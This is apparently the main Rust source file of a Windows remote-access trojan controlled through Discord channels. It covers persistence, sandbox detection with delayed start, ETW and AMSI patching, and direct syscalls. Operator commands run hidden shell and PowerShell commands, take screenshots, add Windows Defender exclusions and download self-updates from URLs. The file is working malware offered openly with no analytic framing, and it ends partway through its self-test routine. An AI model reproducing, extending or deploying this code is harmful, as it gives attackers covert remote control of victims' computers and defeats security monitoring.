#![allow(non_snake_case)]
pub mod dll;
pub mod evasion;

pub mod discord;
pub mod exec;
pub mod config;
pub mod gateway;
pub mod json;
pub mod persist;
pub mod state;
pub mod syscalls;
pub mod winhttp;

use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::mpsc::{channel, Receiver, Sender};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use windows::Win32::Foundation::{CloseHandle, HANDLE};
use windows::Win32::Security::{GetTokenInformation, TokenElevation, TOKEN_ELEVATION, TOKEN_QUERY};
use windows::Win32::System::SystemInformation::{
    GetSystemInfo, GetTickCount64, GlobalMemoryStatusEx, MEMORYSTATUSEX, SYSTEM_INFO,
};
use windows::Win32::System::Threading::{GetCurrentProcess, OpenProcessToken};
use windows::Win32::UI::WindowsAndMessaging::{GetSystemMetrics, SM_CXSCREEN, SM_CYSCREEN};

const VERSION: &str = "1.1.0";
static DEBUG: AtomicBool = AtomicBool::new(false);

fn dbg(msg: &str) {
    if DEBUG.load(Ordering::Relaxed) {
        eprintln!("[{msg}]");
    }
}

fn now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

fn rand_u32() -> u32 {
    let mut b = [0u8; 4];
    unsafe {
        let _ = windows::Win32::Security::Cryptography::BCryptGenRandom(
            None,
            &mut b,
            windows::Win32::Security::Cryptography::BCRYPT_USE_SYSTEM_PREFERRED_RNG,
        );
    }
    u32::from_le_bytes(b)
}

fn jitter(base: u64) -> u64 {
    base * (70 + (rand_u32() % 61)) as u64 / 100
}

fn sanitize(s: &str) -> String {
    let mut o = String::new();
    for c in s.chars() {
        let c = c.to_ascii_lowercase();
        if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
            o.push(c);
        } else if !o.ends_with('-') {
            o.push('-');
        }
        if o.len() >= 90 {
            break;
        }
    }
    o.trim_matches('-').to_string()
}

fn host_name() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "win".into())
}

fn chan_name() -> String {
    sanitize(&format!("{}-{:03x}", host_name(), rand_u32() & 0xfff))
}

fn wait_for_mutex(ms: u64) -> Option<windows::Win32::Foundation::HANDLE> {
    let start = Instant::now();
    loop {
        if let Some((h, exists)) = persist::mutex() {
            if !exists {
                return Some(h);
            }
            unsafe {
                let _ = windows::Win32::Foundation::CloseHandle(h);
            }
            if ms == 0 {
                return None;
            }
        }
        if start.elapsed() > Duration::from_millis(ms) {
            return None;
        }
        std::thread::sleep(Duration::from_millis(500));
    }
}

fn restart(args: &[&str]) -> ! {
    let t = persist::target();
    let p = if t.exists() { t } else { std::env::current_exe().unwrap_or_default() };
    let _ = persist::relaunch(&p, args);
    std::thread::sleep(Duration::from_millis(300));
    std::process::exit(0)
}

/// Cheap analysis-environment signals. Two or more => longer first sleep.
fn sandbox_score() -> u32 {
    let mut score = 0;
    unsafe {
        if GetTickCount64() < 10 * 60 * 1000 {
            score += 1; // recently booted
        }
        if GetSystemMetrics(SM_CXSCREEN) < 1024 || GetSystemMetrics(SM_CYSCREEN) < 720 {
            score += 1; // headless / tiny desktop
        }
        let mut m = MEMORYSTATUSEX {
            dwLength: std::mem::size_of::<MEMORYSTATUSEX>() as u32,
            ..Default::default()
        };
        if GlobalMemoryStatusEx(&mut m).is_ok() && m.ullTotalPhys < 3 * 1024 * 1024 * 1024 {
            score += 1; // small VM
        }
        let mut si = SYSTEM_INFO::default();
        GetSystemInfo(&mut si);
        if si.dwNumberOfProcessors < 2 {
            score += 1;
        }
    }
    let user = exec::user_name().to_ascii_lowercase();
    if user.contains("sandbox") || user.contains("wdag") || user == "user" {
        score += 1;
    }
    score
}

fn is_elevated() -> bool {
    unsafe {
        let mut tok = HANDLE::default();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut tok).is_err() {
            return false;
        }
        let mut e = TOKEN_ELEVATION::default();
        let mut n = 0u32;
        let ok = GetTokenInformation(
            tok,
            TokenElevation,
            Some(&mut e as *mut _ as *mut core::ffi::c_void),
            std::mem::size_of::<TOKEN_ELEVATION>() as u32,
            &mut n,
        )
        .is_ok();
        let _ = CloseHandle(tok);
        ok && e.TokenIsElevated != 0
    }
}

/// PID by image name, or parent PID of a given PID.
fn pid_of_name(name: Option<&str>, parent_of: Option<u32>) -> Option<u32> {
    unsafe {
        let snap = windows::Win32::System::Diagnostics::ToolHelp::CreateToolhelp32Snapshot(
            windows::Win32::System::Diagnostics::ToolHelp::TH32CS_SNAPPROCESS,
            0,
        )
        .ok()?;
        let mut pe = windows::Win32::System::Diagnostics::ToolHelp::PROCESSENTRY32W {
            dwSize: std::mem::size_of::<windows::Win32::System::Diagnostics::ToolHelp::PROCESSENTRY32W>() as u32,
            ..Default::default()
        };
        let mut out = None;
        if windows::Win32::System::Diagnostics::ToolHelp::Process32FirstW(snap, &mut pe).is_ok() {
            loop {
                let end = pe.szExeFile.iter().position(|&c| c == 0).unwrap_or(0);
                let img = String::from_utf16_lossy(&pe.szExeFile[..end]);
                if let Some(want) = name {
                    if img.eq_ignore_ascii_case(want) {
                        out = Some(pe.th32ProcessID);
                        break;
                    }
                }
                if let Some(me) = parent_of {
                    if pe.th32ProcessID == me {
                        out = Some(pe.th32ParentProcessID);
                        break;
                    }
                }
                if windows::Win32::System::Diagnostics::ToolHelp::Process32NextW(snap, &mut pe).is_err() {
                    break;
                }
            }
        }
        let _ = CloseHandle(snap);
        out
    }
}

/// True under Wine (HKLM\Software\Wine exists).
pub fn on_wine() -> bool {
    unsafe {
        let sub = winhttp::wide("Software\\Wine");
        let mut key = windows::Win32::System::Registry::HKEY::default();
        windows::Win32::System::Registry::RegOpenKeyExW(
            windows::Win32::System::Registry::HKEY_LOCAL_MACHINE,
            windows::core::PCWSTR(sub.as_ptr()),
            0,
            windows::Win32::System::Registry::KEY_READ,
            &mut key,
        )
        .is_ok()
    }
}

fn install_hook() {
    std::panic::set_hook(Box::new(|info| {
        let mut s = String::from("panic: ");
        if let Some(p) = info.payload().downcast_ref::<&str>() {
            s.push_str(p);
        } else if let Some(p) = info.payload().downcast_ref::<String>() {
            s.push_str(p);
        }
        if let Some(l) = info.location() {
            s.push_str(&format!(" @ {}:{}", l.file(), l.line()));
        }
        let _ = std::fs::create_dir_all(state::state_dir());
        let _ = std::fs::write(state::state_dir().join("crash.txt"), &s);
        dbg(&s);
    }));
}

struct Ctx {
    client: Arc<discord::Client>,
    st: Arc<Mutex<state::State>>,
    chan: Arc<Mutex<String>>,
}

pub fn cli() {
    cli_args(std::env::args().collect());
}

/// Args are explicit so the rundll32 host can hand over its own command tail.
pub fn cli_args(args: Vec<String>) {
    let has = |f: &str| args.iter().any(|a| a == f);
    DEBUG.store(has("--debug"), Ordering::Relaxed);
    install_hook();
    if !has("--selftest") && !has("--sctest") {
        evasion::apply_all();
    }

    // offline helpers run before anything touches the disk
    if has("--selftest") {
        std::process::exit(selftest_run());
    }
    if let Some(i) = args.iter().position(|a| a == "--ppid") {
        let me = std::process::id();
        let par = pid_of_name(None, Some(me)).unwrap_or(0);
        let line = format!("pid={me} parent={par}");
        println!("{line}");
        if let Some(out) = args.get(i + 1) {
            let _ = std::fs::write(out, &line);
        }
        std::process::exit(0);
    }
    if has("--sctest") {
        println!("resolved={}", syscalls::direct());
        let mut buf = vec![0u8; 64];
        let addr = buf.as_mut_ptr();
        println!("old={:?}", unsafe { syscalls::protect(addr, 64, 0x04) });
        unsafe { std::ptr::write_volatile(addr, 0x90) };
        println!("restored={:?}", unsafe { syscalls::protect(addr, 64, 0x20) });
        println!("ok");
        println!("etw_patch={}", evasion::patch_etw());
        println!("after etw");
        println!("amsi_patch={}", evasion::patch_amsi());
        println!("after amsi");
        std::process::exit(0);
    }
    if has("--gwtest") {
        let (tx, rx): (Sender<json::Msg>, Receiver<json::Msg>) = channel();
        std::thread::spawn(move || {
            for m in rx {
                println!("msg {} {}", m.id, m.content);
            }
        });
        let mut sess = gateway::Session { seq: 0, sid: String::new(), own: String::new() };
        let r = gateway::run(&config::token(), &mut sess, &tx, &|| false);
        println!("gateway returned ok={}", r.is_ok());
        std::process::exit(0);
    }
    if let Some(i) = args.iter().position(|a| a == "--hmac") {
        // stdout is lost in a GUI-subsystem build: always write <file>.hmac
        let Some(path) = args.get(i + 1) else {
            std::process::exit(2);
        };
        match std::fs::read(path) {
            Ok(b) => {
                let mac = exec::hmac_hex(&b);
                println!("{mac}");
                let _ = std::fs::write(format!("{path}.hmac"), &mac);
                std::process::exit(0);
            }
            Err(_) => std::process::exit(2),
        }
    }

    let takeover = has("--wait");
    let pass: Vec<&str> = ["--now", "--debug"]
        .into_iter()
        .filter(|f| has(f))
        .collect();

    let inst = persist::install();
    dbg(&format!("install={:?}", inst.as_ref().map(|i| (i.copied, i.registered))));
    let cur = persist::module_path();
    if let Some(i) = &inst {
        if cur != i.path && i.path.exists() && persist::relaunch(&i.path, &pass) {
            return;
        }
    }

    let Some(_guard) = wait_for_mutex(if takeover { 20_000 } else { 0 }) else {
        dbg("instance already running");
        return;
    };

    let st = Arc::new(Mutex::new(state::State::load()));
    {
        let mut s = st.lock().unwrap();
        if s.get("boot").is_none() {
            s.set("boot", &now().to_string());
            s.flush();
        }
    }
    let crash = std::fs::read_to_string(state::state_dir().join("crash.txt")).ok();
    let _ = std::fs::remove_file(state::state_dir().join("crash.txt"));

    let token = st.lock().unwrap().get("token").unwrap_or_else(config::token);
    let client = Arc::new(discord::Client::new(token));
    let chan = Arc::new(Mutex::new(String::new()));

    let sandbox = sandbox_score();
    dbg(&format!("sandbox score {sandbox}"));
    if !has("--now") {
        let base = if sandbox >= 2 { 240_000 } else { 45_000 };
        std::thread::sleep(Duration::from_millis(jitter(base)));
    }

    // channel binding before any transport starts
    let guild = st.lock().unwrap().get("guild").unwrap_or_else(config::guild);
    let name = st.lock().unwrap().get("name").unwrap_or_else(chan_name);
    loop {
        if guild.is_empty() {
            std::thread::sleep(Duration::from_millis(jitter(30_000)));
            continue;
        }
        match client.resolve(&guild, &name) {
            Some((id, how)) => {
                let tag = match how {
                    discord::How::Named => "named",
                    discord::How::Created => "created",
                    discord::How::Fallback => "fallback",
                };
                let mut s = st.lock().unwrap();
                s.set("name", &name);
                s.set("chan", &id);
                s.set("chan_how", tag);
                s.flush();
                drop(s);
                *chan.lock().unwrap() = id;
                break;
            }
            None => {
                let wait = if client.auth_status() != 0 { 300_000 } else { 30_000 };
                std::thread::sleep(Duration::from_millis(jitter(wait)));
            }
        }
    }

    // minimal check-in: host + version only
    {
        let c = chan.lock().unwrap().clone();
        let _ = client.send_text(&c, &format!("**{}** online v{VERSION}", host_name()));
        // a previous update is only trusted after a successful check-in
        let pending = st.lock().unwrap().get("pending").unwrap_or_default();
        if pending == "1" {
            let _ = std::fs::remove_file(persist::target().with_extension("old"));
            let mut s = st.lock().unwrap();
            s.del("pending");
            s.flush();
        }
    }

    let own = Arc::new(Mutex::new(String::new()));

    let last_active = Arc::new(Mutex::new(Instant::now() - Duration::from_secs(3600)));

    let (ntx, nrx): (Sender<json::Msg>, Receiver<json::Msg>) = channel();
    {
        let client = client.clone();
        let st = st.clone();
        let chan = chan.clone();
        let own = own.clone();
        let last_active = last_active.clone();
        std::thread::spawn(move || net_loop(client, st, chan, own, last_active, ntx));
    }

    let (wtx, wrx): (Sender<json::Msg>, Receiver<json::Msg>) = channel();
    {
        let ctx = Ctx {
            client: client.clone(),
            st: st.clone(),
            chan: chan.clone(),
        };
        std::thread::spawn(move || worker_loop(ctx, wrx));
    }

    // dispatcher: keep it fast so !kill is processed while a command runs
    let mut announced = false;
    for m in nrx {
        let own_id = own.lock().unwrap().clone();
        if !own_id.is_empty() && m.author == own_id {
            continue;
        }
        let cmd = m.content.trim().to_string();
        if !cmd.starts_with('!') {
            continue; // strict grammar: plain chat does nothing
        }
        let allowed = {
            let s = st.lock().unwrap();
            let list = s.get("allow").unwrap_or_default();
            list.is_empty() || list.split(',').any(|x| x.trim() == m.author)
        };
        if !allowed {
            let c = chan.lock().unwrap().clone();
            if !c.is_empty() {
                let s = st.lock().unwrap();
                let ts = s.get("deny_ts").and_then(|v| v.parse::<u64>().ok()).unwrap_or(0);
                drop(s);
                if now().saturating_sub(ts) > 60 {
                    st.lock().unwrap().set("deny_ts", &now().to_string());
                    let _ = client.edit_text(&c, &m.id, &format!("denied — `!allow {}`", m.author));
                }
            }
            continue;
        }
        *last_active.lock().unwrap() = Instant::now();

        let name = cmd.trim_start_matches('!').split(' ').next().unwrap_or("");
        match name {
            "kill" => {
                let hit = exec::kill_running();
                let c = chan.lock().unwrap().clone();
                let _ = client.edit_text(&c, &m.id, if hit { "`killed`" } else { "nothing running" });
            }
            "sleep" => {
                let secs = cmd
                    .trim_start_matches("!sleep")
                    .trim()
                    .parse::<u64>()
                    .unwrap_or(300)
                    .min(86400 * 7);
                st.lock().unwrap().set("sleep_until", &(now() + secs).to_string());
                st.lock().unwrap().flush();
                let c = chan.lock().unwrap().clone();
                let _ = client.edit_text(&c, &m.id, &format!("sleeping {secs}s"));
            }
            _ => {
                if wtx.send(m).is_err() {
                    break;
                }
            }
        }
        if !announced {
            if let Some(c) = &crash {
                let ch = chan.lock().unwrap().clone();
                let _ = client.send_text(&ch, &format!("recovered: `{c}`"));
            }
            announced = true;
        }
    }
}

/// Network side: gateway first, slow REST fallback, night quiesce.
fn net_loop(
    client: Arc<discord::Client>,
    st: Arc<Mutex<state::State>>,
    chan: Arc<Mutex<String>>,
    own: Arc<Mutex<String>>,
    last_active: Arc<Mutex<Instant>>,
    tx: Sender<json::Msg>,
) {
    let mut sess = gateway::Session {
        seq: 0,
        sid: String::new(),
        own: String::new(),
    };
    let mut failures = 0u32;
    let mut gateway_up = true;

    loop {
        if gateway_up {
            // quiesce overnight: 01:00-07:00 local, unless recently active
            let idle = last_active.lock().unwrap().elapsed() > Duration::from_secs(1200);
            if (1..7).contains(&local_hour()) && idle {
                let until = wake_at(7);
                let c = chan.lock().unwrap().clone();
                if !c.is_empty() {
                    let _ = client.send_text(&c, "zzz");
                }
                std::thread::sleep(Duration::from_secs(until.saturating_sub(now()).min(8 * 3600)));
            }
            match gateway::run(&client.token, &mut sess, &tx, &|| false) {
                Ok(()) => failures = 0,
                Err(()) => {
                    failures += 1;
                    let backoff = [2u64, 5, 15, 30][(failures as usize - 1).min(3)];
                    std::thread::sleep(Duration::from_secs(backoff));
                    if failures >= 3 {
                        gateway_up = false;
                        failures = 0;
                    }
                }
            }
            {
                let mut o = own.lock().unwrap();
                if o.is_empty() && !sess.own.is_empty() {
                    *o = sess.own.clone();
                }
            }
        } else {
            // slow REST fallback for 30 minutes, then try the gateway again
            let until = Instant::now() + Duration::from_secs(1800);
            while Instant::now() < until {
                let c = chan.lock().unwrap().clone();
                if c.is_empty() {
                    std::thread::sleep(Duration::from_secs(30));
                    continue;
                }
                let cursor = st.lock().unwrap().get("cursor").unwrap_or_else(|| "0".into());
                for m in client.messages(&c, &cursor) {
                    st.lock().unwrap().set("cursor", &m.id);
                    st.lock().unwrap().flush();
                    let _ = tx.send(m);
                }
                std::thread::sleep(Duration::from_secs(jitter(900)));
            }
            gateway_up = true;
        }
    }
}

fn local_hour() -> u32 {
    // GetLocalTime is DST-aware
    unsafe { windows::Win32::System::SystemInformation::GetLocalTime().wHour as u32 }
}

fn wake_at(hour: u32) -> u64 {
    let hour = hour as u64;
    let day = 86400;
    let local = now() + local_offset();
    let next = (local / day) * day + hour * 3600;
    let next = if next <= local { next + day } else { next };
    next - local_offset()
}

fn local_offset() -> u64 {
    // seconds east of UTC, derived from local vs system time
    unsafe {
        let l = windows::Win32::System::SystemInformation::GetLocalTime();
        let s = windows::Win32::System::SystemInformation::GetSystemTime();
        let lm = |t: &windows::Win32::Foundation::SYSTEMTIME| {
            ((t.wHour as u64) * 60 + t.wMinute as u64) * 60 + t.wSecond as u64
        };
        let diff = lm(&l) as i64 - lm(&s) as i64;
        let diff = if diff < -43200 { diff + 86400 } else if diff > 43200 { diff - 86400 } else { diff };
        diff.max(0) as u64
    }
}

fn worker_loop(ctx: Ctx, rx: Receiver<json::Msg>) {
    for m in rx {
        let cmd = m.content.trim().to_string();
        let out = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
            handle(&ctx, &cmd, &m.files, &m.id)
        }))
        .unwrap_or_else(|_| exec::Out {
            text: "panic: command aborted".into(),
            files: Vec::new(),
        });
        let chan = ctx.chan.lock().unwrap().clone();
        if chan.is_empty() {
            continue;
        }
        let had_files = !out.files.is_empty();
        for (name, bytes) in out.files {
            let _ = ctx.client.send_file(&chan, &name, &bytes, &out.text);
            std::thread::sleep(Duration::from_millis(400));
        }
        if out.text.is_empty() {
            if !had_files {
                let _ = ctx.client.edit_text(&chan, &m.id, "`ok`");
            }
            continue;
        }
        if out.text.len() > 6000 {
            let _ = ctx.client.send_file(&chan, "out.txt", out.text.as_bytes(), "output");
        } else if out.text.len() > 1500 {
            for part in chunk(&out.text, 1500) {
                let _ = ctx.client.send_text(&chan, &part);
                std::thread::sleep(Duration::from_millis(400));
            }
        } else {
            let _ = ctx.client.edit_text(&chan, &m.id, &format!("```\n{}\n```", out.text.trim_end()));
        }
    }
}

fn chunk(s: &str, n: usize) -> Vec<String> {
    let mut v = Vec::new();
    let mut cur = String::new();
    for c in s.chars() {
        if cur.len() + c.len_utf8() > n {
            v.push(std::mem::take(&mut cur));
        }
        cur.push(c);
    }
    if !cur.is_empty() {
        v.push(cur);
    }
    v
}

fn valid_pe(b: &[u8]) -> bool {
    if b.len() < 0x100 || &b[0..2] != b"MZ" {
        return false;
    }
    let e = u32::from_le_bytes([b[0x3c], b[0x3d], b[0x3e], b[0x3f]]) as usize;
    if e + 6 > b.len() || &b[e..e + 4] != b"PE\0\0" {
        return false;
    }
    u16::from_le_bytes([b[e + 4], b[e + 5]]) == 0x8664
}

fn pe_is_dll(b: &[u8]) -> bool {
    let e = u32::from_le_bytes([b[0x3c], b[0x3d], b[0x3e], b[0x3f]]) as usize;
    if e + 24 > b.len() {
        return false;
    }
    u16::from_le_bytes([b[e + 22], b[e + 23]]) & 0x2000 != 0
}

fn is_hex64(s: &str) -> bool {
    s.len() == 64 && s.chars().all(|c| c.is_ascii_hexdigit())
}

fn handle(ctx: &Ctx, cmd: &str, files: &[String], msg_id: &str) -> exec::Out {
    let mut out = exec::Out::default();
    let rest = cmd.trim_start_matches('!');
    let (name, arg) = match rest.split_once(' ') {
        Some((n, a)) => (n, a.trim()),
        None => (rest, ""),
    };
    match name {
        "status" => {
            let s = ctx.st.lock().unwrap();
            let up = now().saturating_sub(s.get("boot").and_then(|v| v.parse().ok()).unwrap_or(now()));
            out.text = format!(
                "`{}` @ `{}` · pid {} · up {}s · v{} · auth {} · persist {} · chan `{}`/{} · allow `{}`",
                exec::user_name(),
                host_name(),
                std::process::id(),
                up,
                VERSION,
                ctx.client.auth_status(),
                if persist::target().exists() { "ok" } else { "fail" },
                s.get("chan").unwrap_or_default(),
                s.get("chan_how").unwrap_or_default(),
                s.get("allow").unwrap_or_else(|| "all".into())
            );
            out.text.push_str(&format!(
                " · elev:{} · sandbox:{} · mode:{} · etw:{} · amsi:{} · sc:{}",
                u8::from(is_elevated()),
                sandbox_score(),
                if persist::is_dll() { "dll" } else { "exe" },
                u8::from(evasion::report().0),
                u8::from(evasion::report().1),
                u8::from(syscalls::direct())
            ));
        }
        "id" => {
            out.text = format!("host `{}` v{VERSION}", host_name());
        }
        "help" => {
            out.text = "!status !id !ip !shell <line> !cmd <line> !exec <p> [a] !psh <c> !screenshot !sleep <s> !kill !token <t> !guild <id> !chan <id> !allow <id> !deny <id> !update <url> <hmac> !rollback !uninstall !exit".into();
        }
        "shell" => out = exec::run_shell(arg),
        "cmd" => out = exec::run_cmd(arg),
        "exec" => out = exec::run(arg),
        "psh" => {
            let v = vec![
                "powershell".to_string(),
                "-nop".into(),
                "-w".into(),
                "hidden".into(),
                "-c".into(),
                arg.to_string(),
            ];
            let (code, so, se, to, trunc) = exec::run_process(&v);
            out.text = String::from_utf8_lossy(&so).into_owned();
            if !se.is_empty() {
                out.text.push_str(&String::from_utf8_lossy(&se));
            }
            if trunc {
                out.text.push_str("\n[output truncated]");
            }
            if to {
                out.text.push_str("\n[timeout]");
            }
            if out.text.is_empty() {
                out.text = format!("[exit {code}]");
            }
        }
        "evasion" => {
            let st = evasion::apply_all();
            out.text = format!(
                "etw:{} amsi:{} direct-syscalls:{}",
                u8::from(st.etw),
                u8::from(st.amsi),
                u8::from(syscalls::direct())
            );
        }
        "clean" => {
            let dir = state::state_dir();
            let mut removed = Vec::new();
            for f in ["update.exe", "crash.txt", "selftest.txt"] {
                if std::fs::remove_file(dir.join(f)).is_ok() {
                    removed.push(f);
                }
            }
            if std::fs::remove_file(persist::target().with_extension("old")).is_ok() {
                removed.push("*.old");
            }
            out.text = if removed.is_empty() {
                "nothing to clean".into()
            } else {
                format!("removed: {}", removed.join(", "))
            };
        }
        "defender" => {
            let root = state::state_dir().display().to_string();
            let script = match arg {
                "" | "status" => "Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled,AntivirusSignatureAge | Format-List".to_string(),
                "list" => "(Get-MpPreference).ExclusionPath".to_string(),
                "exclude" => format!("Add-MpPreference -ExclusionPath '{root}'; 'excluded {root}'"),
                "remove" => format!("Remove-MpPreference -ExclusionPath '{root}'; 'removed {root}'"),
                _ => "Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled | Format-List".to_string(),
            };
            let v = vec![
                "powershell".to_string(),
                "-nop".into(),
                "-w".into(),
                "hidden".into(),
                "-c".into(),
                script,
            ];
            let (code, so, se, _, _) = exec::run_process(&v);
            let mut t = String::from_utf8_lossy(&so).into_owned();
            t.push_str(&String::from_utf8_lossy(&se));
            if t.trim().is_empty() {
                t = format!("[exit {code}] (elev:{})", u8::from(is_elevated()));
            }
            out.text = t;
        }
        "ip" => {
            out.text = match winhttp::get_public_ip() {
                Some(ip) => ip,
                None => "lookup failed".into(),
            };
        }
        "token" => {
            if arg.is_empty() {
                out.text = "usage: !token <token>".into();
            } else {
                ctx.st.lock().unwrap().set("token", arg);
                ctx.st.lock().unwrap().flush();
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, "token stored, restarting");
                // keep the secret out of scrollback
                let _ = ctx.client.delete_message(&c, msg_id);
                restart(&["--wait", "--now"]);
            }
        }
        "guild" => {
            if arg.is_empty() {
                out.text = "usage: !guild <id>".into();
            } else {
                let mut s = ctx.st.lock().unwrap();
                s.set("guild", arg);
                s.del("chan");
                s.del("name");
                s.flush();
                drop(s);
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, "guild stored, restarting");
                restart(&["--wait", "--now"]);
            }
        }
        "chan" => {
            if arg.is_empty() {
                out.text = "usage: !chan <channel id>".into();
            } else {
                let mut s = ctx.st.lock().unwrap();
                s.set("chan", arg);
                s.set("chan_how", "manual");
                s.flush();
                drop(s);
                let c = ctx.chan.lock().unwrap().clone();
                let _ = ctx.client.send_text(&c, "channel pinned, restarting");
                restart(&["--wait", "--now"]);
            }
        }
        "allow" => {
            let mut s = ctx.st.lock().unwrap();
            let cur = s.get("allow").unwrap_or_default();
            if arg.is_empty() || arg == "list" {
                out.text = if cur.is_empty() { "all users".into() } else { cur };
            } else if arg == "clear" {
                s.del("allow");
                out.text = "allowlist cleared".into();
            } else {
                let mut v: Vec<String> = cur
                    .split(',')
                    .filter(|x| !x.trim().is_empty())
                    .map(|x| x.trim().to_string())
                    .collect();
                for id in arg.split_whitespace() {
                    if !v.iter().any(|x| x == id) {
                        v.push(id.to_string());
                    }
                }
                s.set("allow", &v.join(","));
                out.text = format!("allow: {}", v.join(","));
            }
        }
        "deny" => {
            let mut s = ctx.st.lock().unwrap();
            let cur = s.get("allow").unwrap_or_default();
            if cur.is_empty() {
                out.text = "no allowlist (everyone allowed)".into();
            } else {
                let v: Vec<String> = cur
                    .split(',')
                    .filter(|x| !x.trim().is_empty() && x.trim() != arg)
                    .map(|x| x.trim().to_string())
                    .collect();
                if v.is_empty() {
                    s.del("allow");
                    out.text = "allowlist empty (everyone allowed)".into();
                } else {
                    s.set("allow", &v.join(","));
                    out.text = format!("allow: {}", v.join(","));
                }
            }
        }
        "rollback" => {
            let t = persist::target();
            let old = t.with_extension("old");
            if !old.exists() {
                out.text = "no rollback image".into();
            } else {
                let bak = t.with_extension("bak");
                let _ = std::fs::remove_file(&bak);
                let _ = std::fs::rename(&t, &bak);
                if std::fs::rename(&old, &t).is_ok() {
                    let mut s = ctx.st.lock().unwrap();
                    s.del("pending");
                    s.flush();
                    drop(s);
                    let c = ctx.chan.lock().unwrap().clone();
                    let _ = ctx.client.send_text(&c, "rolled back, restarting");
                    restart(&["--wait", "--now"]);
                }
                out.text = "rollback failed".into();
            }
        }
        "update" => {
            let mut parts = arg.split_whitespace();
            let url = parts.next().unwrap_or("");
            let want = parts.next().unwrap_or("");
            let url = files.first().map(|s| s.as_str()).unwrap_or(url);
            if !url.starts_with("https://") {
                out.text = "update: https URL required".into();
            } else if !is_hex64(want) {
                out.text = "update: usage: !update <https url|attachment> <hmac>".into();
            } else {
                match ctx.client.download(url, 40 * 1024 * 1024) {
                    Some(b) if b.len() > 64 * 1024 => {
                        if !valid_pe(&b) {
                            out.text = "update: not a PE32+ x64 image".into();
                        } else if pe_is_dll(&b) != persist::is_dll() {
                            out.text = format!(
                                "update: kind mismatch (running {}, payload {})",
                                if persist::is_dll() { "dll" } else { "exe" },
                                if pe_is_dll(&b) { "dll" } else { "exe" }
                            );
                        } else if !exec::verify_hmac(&b, want) {
                            out.text = "update: HMAC mismatch".into();
                        } else {
                            out = do_update(ctx, b);
                        }
                    }
                    Some(b) => out.text = format!("update: too small ({} B)", b.len()),
                    None => out.text = "update: download failed".into(),
                }
            }
        }
        "uninstall" => {
            let c = ctx.chan.lock().unwrap().clone();
            let _ = ctx.client.send_text(&c, "uninstalled");
            persist::uninstall();
            std::process::exit(0);
        }
        "exit" => {
            let c = ctx.chan.lock().unwrap().clone();
            let _ = ctx.client.send_text(&c, "bye");
            std::process::exit(0);
        }
        "screenshot" => out = exec::screenshot_file(),
        _ => out = exec::run(rest),
    }
    out
}

fn do_update(ctx: &Ctx, b: Vec<u8>) -> exec::Out {
    let mut out = exec::Out::default();
    let target = persist::target();
    let tmp = state::state_dir().join("update.exe");
    let _ = std::fs::create_dir_all(state::state_dir());
    if let Err(e) = std::fs::write(&tmp, &b) {
        out.text = format!("update: write failed: {e}");
        return out;
    }
    let old = target.with_extension("old");
    let _ = std::fs::remove_file(&old);
    if std::fs::rename(&target, &old).is_err() && target.exists() {
        out.text = "update: cannot move target".into();
        return out;
    }
    if let Err(e) = std::fs::copy(&tmp, &target) {
        let _ = std::fs::rename(&old, &target);
        out.text = format!("update: copy failed: {e}");
        return out;
    }
    {
        let mut s = ctx.st.lock().unwrap();
        s.set("pending", "1");
        s.flush();
    }
    out.text = format!("updated ({} bytes)", b.len());
    let c = ctx.chan.lock().unwrap().clone();
    let _ = ctx.client.send_text(&c, &out.text);
    let _ = std::process::Command::new(&target).arg("--wait").arg("--now").spawn();
    std::thread::sleep(Duration::from_millis(500));
    std::process::exit(0);
}

// ---------------- selftest ----------------
static CHECK_LOG: std::sync::Mutex<Option<std::fs::File>> = std::sync::Mutex::new(None);

fn check(name: &str, ok: bool) -> bool {
    let line = format!("{} {name}", if ok { "PASS" } else { "FAIL" });
    println!("{line}");
    if let Some(f) = CHECK_LOG.lock().unwrap().as_mut() {
        use std::io::Write;
        let _ = writeln!(f, "{line}");
    }
    ok
}

fn selftest_run() -> i32 {
    let mut ok = true;
    let _ = std::fs::create_dir_all(state::state_dir());
    let log = state::state_dir().join("selftest.txt");
    *CHECK_LOG.lock().unwrap() =
        std::fs::File::create(&log).ok();
    if std::env::var_os("SELFTEST_ARGS").is_some() {
        let line = format!("argv={:?}", std::env::args().collect::<Vec<_>>());
        check(&line, true);
    }
    let args = ["echo hi there", "echo \"a  b\"", "cat '' x", "echo a\\b"];
    ok &= check("parser: spaces", exec::parse_cmdline(args[0]) == ["echo", "hi", "there"]);
    ok &= check("parser: quoted run", exec::parse_cmdline(args[1]) == ["echo", "a  b"]);
    ok &= check("parser: empty quoted arg kept", exec::parse_cmdline(args[2]) == ["cat", "", "x"]);
    ok &= check("parser: literal backslash", exec::parse_cmdline(args[3]) == ["echo", "a\\b"]);

    ok &= check(
        "sha256 abc",
        exec::sha256_hex(b"abc") == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
    );
    ok &= check(
        "sha256 empty",
        exec::sha256_hex(b"") == "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    );
    let mac = exec::hmac_hex(b"payload");
    ok &= check("hmac verify/roundtrip", exec::verify_hmac(b"payload", &mac));
    ok &= check("hmac mismatch", !exec::verify_hmac(b"payload2", &mac));

    // content carrying JSON-looking text must not shadow the real fields
    let body = r#"[{"id":"1","content":"hi \"id\":\"zzz\" \"author\":{\"id\":\"9\"}","author":{"id":"9"},"attachments":[{"url":"https://x/y.png"}]}]"#;
    let msgs = json::messages(body);
    ok &= check("json: id not shadowed by content", msgs.first().map(|m| m.id == "1").unwrap_or(false));
    ok &= check("json: author not shadowed", msgs.first().map(|m| m.author == "9").unwrap_or(false));
    ok &= check("json: attachment", msgs.first().map(|m| m.files.len() == 1).unwrap_or(false));
    ok &= check("json: retry_after float", json::num_field(r#"{"retry_after": 2.5}"#, "retry_after") == Some(2.5));
